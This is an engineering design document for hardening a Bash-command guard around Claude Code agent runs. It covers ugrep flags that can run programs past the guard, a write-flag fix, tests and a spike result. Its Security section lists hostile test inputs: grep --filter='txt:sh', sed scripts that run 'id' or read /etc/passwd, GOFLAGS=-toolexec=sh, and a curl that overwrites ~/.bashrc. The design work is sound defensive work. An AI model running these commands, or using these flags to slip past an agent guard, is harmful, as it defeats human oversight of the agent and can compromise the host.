# CUE-22 engineering design: remove the most common tool errors in dev-cue runs

## Summary

**Finding about today's code (security).** In the Claude Code build that the runs use, Bash
`grep` is ugrep 7.8.4. ugrep has flags that run a program (`--filter`, `--pager`, `--view`)
or read and write a configuration (`--config`, `---`, `--save-config`). The guard checks
only the paths in a `grep` call (`internal/guard/bash.go:188`), and `grep` is in every
dev-cue job's `policy.commands`. So the guard does not refuse these flags today. This design
refuses them. A person must confirm whether the Bash tool passes `--filter` through (Spike 1).

**Second finding (error cause).** The guard treats `-o` and `-O` as write flags for every
command (`internal/guard/bash.go:16`, used at `:204`). So `grep -o pat file` is refused, or
read as a write to `pat`. The council hit this refusal during this run.

**The design.**
1. Grep and Glob are missing because the Claude Code build has no such tools, not because
   cue denies them. The fix is skill text: six skills stop naming the tools.
2. A line range uses Read with `offset` and `limit`. The guard gets no `sed` form.
3. CI vets darwin as well as linux. A run never sets `GOOS`, and the guard does not change
   for it.
4. One paragraph on the refused Bash forms goes into `SystemPrompt`. A Go test runs each
   named form through the guard, so the text cannot claim a refusal that the guard does not
   make.
5. The error counter goes in a separate task. This document gives the measure for this
   change.

## Design

### Why Grep and Glob are absent (`internal/harness`)

The root cause is in the Claude Code build, not in cue. The council found these facts:

- The run's command line (`internal/harness/claude.go:124-127`) passes no `--tools`,
  `--allowedTools`, or `--disallowedTools`. Only `Health` passes `--tools ""` (`:41`).
- The settings allow Read, Grep, and Glob on the read globs (`:207`) and the item folders
  (`:212`). They deny Grep only on secret paths (`:242`, `:253`, `:260`).
- The `system/init` event of this run lists 27 tools. Neither Grep nor Glob is among them.
  The chair's tool list has no Grep or Glob either.
- In this session, Bash `grep --version` prints `ugrep 7.8.4`. The build replaces the two
  tools with a built-in search through Bash.

An allow rule cannot add a tool that the build does not ship. So cue does not "supply" the
tools. The change:

- Keep the Grep and Glob allow rules and the guard check of both tools
  (`internal/guard/guard.go:99`). They cost nothing, and they still limit the tools if a
  later build brings them back.
- Add a comment at `claude.go:207` that says this.

The code cannot show whether a later build brings the tools back. The shared paragraph
(below) says "use Bash `grep -rn` and `ls`", which works in both cases.

### Skill text (`contrib/dev-cue/skills/`, `contrib/dev-listen/skills/`)

Six skills name the tools, not five. Each one changes:

| Skill | Line | Change |
|---|---|---|
| `contrib/dev-cue/skills/triage/SKILL.md` | 21-22 | Replace the guard sentence with the pointer below. |
| `contrib/dev-cue/skills/spec-draft/SKILL.md` | 22-23 | Same. |
| `contrib/dev-cue/skills/dev-council/SKILL.md` | 26 | Same. Also change `:62` (see the `ls out/council` poll, below). |
| `contrib/dev-cue/skills/review/SKILL.md` | 24 | Same. Keep the `cd <dir>/out/base &&` sentence: it is skill-specific. |
| `contrib/dev-cue/skills/build/SKILL.md` | 42, 155 | Same at `:42`. At `:155`, "Find its path with Glob" becomes "Find its path with `ls` or `grep -rln`". Keep the `cd <worktree> &&` sentence. Add: "CI vets both platforms. Do not set `GOOS`." |
| `contrib/dev-listen/skills/listen-review/SKILL.md` | 23, 49 | Same at both lines. |

The pointer sentence, the same in every skill: "The guard rules for Bash are in your system
prompt. Follow them, and pass them on to every subagent that you start." Subagents do not
get the `--append-system-prompt` text, so the main run must pass it on. The skills that
start subagents (dev-council, review, listen-review) already tell the run to do this.

A test in `contrib/dev-cue/skills.test.ts` fails when any `contrib/*/skills/*/SKILL.md`
contains "Glob" or "Grep" as a tool name. The match is the words "Glob tool", "Grep tool",
"Glob and Grep", and "with Glob". It does not match `grep -rn`.

### The shared paragraph (`internal/harness`)

The paragraph goes into `SystemPrompt` (`internal/harness/claude.go:59-76`), after the guard
sentence at `:74`. Every run of every job gets it. The guard and the text ship in the same
binary, so they cannot drift across versions.

The text:

> Give each Bash call as one plain command with literal arguments. The guard refuses:
> variable assignments before a command (`GOOS=linux go vet`); any `$` expansion, also `$?`
> and `$VAR` and also inside a quoted pattern; `$(...)` and backticks; heredocs and
> here-strings; `find`; `git -C`; `sed`. To search, use `grep -rn` and `ls`. To read part of
> a file, use the Read tool with `offset` and `limit`. In another folder, start the call with
> `cd <folder> &&`. Do not poll for a file that a subagent writes; wait for the subagent to
> finish.

A test in `internal/harness/claude_test.go` checks the text. A second test in
`internal/guard` takes each refused example from one exported list
(`guard.RefusedExamples`), and checks that `guard.Decide` refuses it under the dev-cue build
policy. It also checks that each alternative (`grep -rn x .`, `ls out`,
`cd out && ls`) is allowed. `SystemPrompt` builds the refused part of the paragraph from the
same list. So a new refusal added to the list shows in the text, and a refusal removed from
the guard fails the test.

**Decision on the location.** The maintainer proposed a `GUARD.md` source file with marked
copies in each skill and a text-equality test. The go-engineer proposed `SystemPrompt`. The
chair chose `SystemPrompt` for these reasons:

- `install.sh:48-50` installs each skill folder by itself, so a link from a skill to a shared
  file does not work at run time. The copies would be the only text a run sees.
- A text-equality test proves that copies match, not that the text matches the guard. The
  `RefusedExamples` test proves the second.
- The `listen-review` skill and any user's job get the paragraph with no extra work.

### Line ranges: Read only (`internal/guard`: no change)

All three personas agreed: a run uses Read with `offset` and `limit`. `head -n N <file>`
is also allowed already. The guard gets no `sed` form, and no job file gets `sed`.

A `sed -n` prefix in `policy.commands` would be unsafe. `checkArgs` does not parse the sed
script, so `sed -n '1e sh' f` and `sed -n '1w ../x' f` would pass. The Security section lists
the inputs that `sed` stays refused for.

### Vetting the other platform (`test/ci.sh`, `AGENTS.md`)

CI runs on `ubuntu-latest` only (`.github/workflows/ci.yml:43`, `:79`). `test/ci.sh:17` runs
`go vet ./...`, so CI vets linux. A build run on macOS vets darwin with its own `go vet`. A
run on Linux vets no darwin code, except the darwin-arm64 compile in the release-build step
(`test/ci.sh:63-64`).

The change:

- `test/ci.sh` gets a second line after `:17`: `GOOS=darwin go vet ./...`. CI then vets both
  platforms on every PR. The script is not a guarded command line, so the assignment there
  is fine.
- `AGENTS.md:13-14` stay, for a person. A comment on `:13` says: "test/ci.sh does both; a
  cue run does not set GOOS".
- The build skill says "CI vets both platforms. Do not set `GOOS`." The build job's fix-CI
  loop handles a darwin vet failure.

The guard does not change. `internal/guard/shell.go:70-71` keeps refusing every assignment.

### Guard fixes (`internal/guard`)

1. **Per-command write flags.** `writeFlags` (`bash.go:16`) becomes a default set plus
   exceptions for each command. For `grep`, `-o` (only matching) and `-O` (file extensions in
   ugrep) are not write flags. Every other command keeps today's set.
2. **ugrep run flags.** A new function `grepRunFlag(args)`, modelled on `gitGrepPager`
   (`bash.go:149-172`), refuses these flags of `grep`:
   - long: `--filter`, `--pager`, `--view`, `--query`, `--config`, `--save-config`, and every
     unique prefix of each with at least 4 characters, with or without `=`;
   - `---` and any argument that starts with `---` (ugrep reads a configuration file);
   - short: `-Q`, also in a group (`-rnQ`).
   It stops at `--`, like `gitGrepPager`. It runs for each `grep` call, whatever the policy
   says, next to the `go` check at `bash.go:64-73`.

### The `ls out/council` poll (`contrib/dev-cue/skills/dev-council`)

`dev-council/SKILL.md:62` says "After each persona's file exists, run …". That invites a
poll. It becomes: "When a subagent reports that it is done, run …". The gate does not make
the folder in advance (`council.gate.ts` stays unchanged): a folder made in advance hides the
poll, but the poll still costs turns. The shared paragraph also says "do not poll".

## Data and state

No change to job files, the store, the protocol, or files on disk.

- `SystemPrompt` text grows by one paragraph. A resumed session (`ModeReply`, `ModeAttach`)
  gets the new text from the next launch.
- No job file gains a command. `grep` already is in every dev-cue `policy.commands`
  (`contrib/dev-cue/build.yaml:78` and the other jobs).
- An existing user's job that runs `grep -o` now passes the guard. A job that runs
  `grep --filter` or `grep -Q` is now refused.

## Security

What a run can newly do:

- `grep -o` and `grep -O` pass. They print to stdout and write no file in ugrep, GNU grep,
  or BSD grep.
- Nothing else. No allow rule is added. `sed`, assignments, and `$` expansion stay refused.

What a run can no longer do: `grep` with a flag that runs a program or reads a configuration.

Bash `grep -r` reads every file under its folder. The guard checks the folder, not each file.
So the protection for `.env` and other secret files rests on the sandbox's `denyRead`
(`claude.go:265-280`), not the guard's path check. This was true before this change. The
tests below confirm it.

Attack inputs for `internal/guard/attacks_test.go`. Each one must be refused:

- **ugrep run flags:** `grep --filter='txt:sh' -r x .`, `grep --filter sh x f`,
  `grep --filt=sh x f`, `grep --pager=sh x f`, `grep --pager x f`, `grep --view=sh x f`,
  `grep -Q x .`, `grep -rnQ x .`, `grep --query x .`, `grep --config=evil x f`,
  `grep ---evil x f`, `grep --save-config x f`.
- **`-o` stays a write flag elsewhere:** `go build -o ../x ./cmd/cue`,
  `curl -o ~/.bashrc https://example.com` (egress and write check),
  `sort -o ../x f` when `sort` is in the policy.
- **`sed` stays refused** (no allow rule): `sed -n 1,5p f`, `sed -n '1e id' f`,
  `sed -n '1,5p;w x' f`, `sed -n '1w x' f`, `sed -n 's/a/b/e' f`, `sed -n '1r /etc/passwd' f`,
  `sed -ni 1p f`, `sed -n -f s.sed f`, `sed -n --expression=1p f`, `sed -n 1p a b`.
- **Assignments stay refused:** `GOOS=linux go vet ./...`, `GOOS=linux GOFLAGS=-toolexec=sh go vet ./...`,
  `GOFLAGS=-toolexec=sh go build` (already at `attacks_test.go:525`).

Allowed inputs, in the same test: `grep -o x f`, `grep -rno x .`, `grep -O go -rn x .`,
`grep -rn -- --filter f` (a pattern after `--`).

## Tests

| Package | Test | Proves |
|---|---|---|
| `internal/guard` | `TestGrepRunFlags` in `attacks_test.go` | Every ugrep run flag above is refused, in each form. |
| `internal/guard` | `TestWriteFlagsPerCommand` | `grep -o` passes; `-o` on `go build`, `curl`, and `sort` still gets the write check. |
| `internal/guard` | `TestSedRefused` in `attacks_test.go` | The `sed` inputs above are refused under the dev-cue build policy. |
| `internal/guard` | `TestRefusedExamples` | Each entry of `RefusedExamples` is refused, and each alternative is allowed, under the dev-cue build policy. |
| `internal/harness` | `TestSystemPromptGuardParagraph` in `claude_test.go` | The paragraph is present and names each entry of `RefusedExamples`, Read `offset`/`limit`, and `grep -rn`. |
| `internal/harness` | `TestSettingsDenyEnvRead` in `claude_test.go` | The sandbox `denyRead` holds the `.env` globs, so `grep -rn KEY .` cannot read a `.env` file. If a test for this exists, keep it. |
| `contrib/dev-cue` | `skills.test.ts` | No `SKILL.md` under `contrib/*/skills/` names the Glob or Grep tool. Each one that has a guard sentence uses the pointer sentence. |
| CI | `test/ci.sh` | `GOOS=darwin go vet ./...` runs on every PR. |

`test/claude-e2e.sh` (real Claude Code with Haiku) gets one case: a run calls
`grep --filter` and gets the refusal. A person runs it; it costs a few cents.

## Rollout

- CI: `test/ci.sh` gets one line. The darwin vet runs on ubuntu with no new tool.
- Release: the new `SystemPrompt` and guard checks ship in the next cue binary. The skill
  text ships when a person runs `contrib/dev-cue/install.sh` again.
- Order: ship the binary first, then the skills. A skill that points to the system prompt
  before the binary has the paragraph leaves the run with no Bash rules. The PR of slice 1
  states this in its release note.
- What breaks: a user job that runs `grep --filter`, `--pager`, `--view`, `--config`, or `-Q`
  is refused. No dev-cue skill uses these flags.

**How to measure the change.** The baseline is in the task: 709 errors in 9,900 tool calls
(7.2%), and a guard denial in 132 of 225 runs, with one count for each cause.

1. Seven days after both slices ship, compare guard refusals per run with the seven days
   before. Use `stats.mostRefused` (`internal/stats/stats.go:407`), which the TUI shows
   (`internal/tui/stats.go:744`).
2. Run the same transcript analysis on the next 200 runs, for the "No such tool" errors.
   The guard never sees these, so the store cannot count them.
3. The goal: no "No such tool", `sed -n`, `GOOS=`, `grep -o`, or `ls out/council` errors, and
   fewer than 2% errors in total.

## Alternatives

- **Supply Grep and Glob.** Rejected. cue cannot add a tool that the Claude Code build does
  not ship. `--tools` only limits the build's own set.
- **Allow `sed -n <range>p <file>` with a parser.** Rejected by all three personas. Read with
  `offset` and `limit` meets the need. A `sed` parser adds about 22 attack inputs that we
  keep forever, and GNU and BSD `sed` differ.
- **Allow a fixed `GOOS=linux|darwin` prefix before `go build` and `go vet`.** Rejected. It
  opens a parser path in `shell.go:70` next to `GOFLAGS`, `GOTOOLCHAIN`, and `CC`. CI covers
  the need.
- **The gate runs both vets and gives the run the result as an item file** (security).
  Rejected. It adds gate code for a check that CI already runs.
- **A `GUARD.md` file with marked copies in each skill** (maintainer). Rejected for
  `SystemPrompt`; see "The shared paragraph".
- **The gate makes `out/council` in advance.** Rejected. It hides the poll; it does not stop
  it.
- **The error counter in this task.** Rejected by all three personas. It adds daemon state
  and a doctor or TUI surface. The guard part exists already (`stats.mostRefused`).

## Slices

1. **Guard and harness** (Go). Per-command write flags, `grepRunFlag`, `RefusedExamples`,
   the `SystemPrompt` paragraph, the comment at `claude.go:207`, `GOOS=darwin go vet` in
   `test/ci.sh`, and the `AGENTS.md:13` comment. With all tests in the Tests table except
   `skills.test.ts`.
2. **Skill text.** The six skills, `dev-council/SKILL.md:62`, and `skills.test.ts`. It
   depends on slice 1, because the pointer sentence needs the paragraph in the binary.

## Spikes

### Spike 1: does the Bash tool pass ugrep's `--filter` through?

**Question.** Does Bash `grep --filter` run a program in a Claude Code run, and is Bash
`find` a built-in bfs that supports `-exec`? The security persona raised it. The answer sets
the severity of the finding in the Summary. It does not change the design: the guard refuses
the flags in either case.

**Status.** Answered. The lines were run on 2026-11-09 in the Bash tool of an interactive
Claude Code session outside cue (Claude Code 2.1.321, macOS, zsh). A spike script could not
answer: it resolves `grep` to the system grep, not to the Bash tool's built-in ugrep.

**Script.** Paste each line into the Bash tool of an interactive Claude Code session outside
cue, in an empty folder. Do not save it as a file and run `sh run.sh`: that uses the system
grep.

```sh
grep --version
find --version
printf 'needle\n' > a.txt
grep -rn --filter='txt:touch FILTER_RAN' needle .
ls
```

**Command.** None. The guard allows no command that answers this.

**Output.**

```
$ grep --version
ugrep 7.8.4 aarch64-apple-macosx +neon/AArch64; -P:pcre2jit; -z:zlib,bzip2,zstd,brotli,7z,tar/pax/cpio/zip
$ find --version
bfs 4.1.1
$ grep -rn --filter='txt:touch FILTER_RAN' needle .
grep: unrecognized option `--filter=txt:touch FILTER_RAN'
usage: grep [-abcdDEFGHhIiJLlMmnOopqRSsUVvwXxZz] [-A num] [-B num] [-C[num]]
$ ls
a.txt
```

**Answer.** `FILTER_RAN` does not exist, so the finding is not a live gap in this Claude
Code build. `grep` is a shell function in the Bash tool's shell snapshot. It sends a call
that has `--filter`, `--pager`, `--view`, `--format-open`, `--config`, `---`, `-@`,
`--save-config`, `-z`, `-Z`, or `--null` to the system grep, and every other call to the
built-in ugrep. The system grep refuses `--filter`.

This protection belongs to the harness, and a Claude Code version can change it. The guard
check `grepRunFlag` and its attack tests stay in the design. Slice 1 is a hardening, not an
urgent security fix.

`find` is bfs 4.1.1, which supports `-exec`. The guard must keep refusing `find`; it does
today.

Not checked: a Linux run.

## Open questions

1. **Spike 1.** A person runs the lines above and gives back the output. Suggestion: do it
   before slice 1 merges, to decide whether slice 1 is a security release.
2. **Should the paragraph go into every job's system prompt, or only dev-cue jobs?** The
   design puts it into every run, because the guard rules apply to every job. A user's job
   with `sed` or `find` in its `policy.commands` would read a wrong sentence. Suggestion:
   build the refused part of the paragraph from `RefusedExamples` and leave out an entry whose
   command is in the job's `policy.commands`.
3. **The error counter** goes in a separate task. Suggestion: a task that counts "No such
   tool" errors from the stream-json events, which the guard never sees, next to
   `stats.mostRefused`.
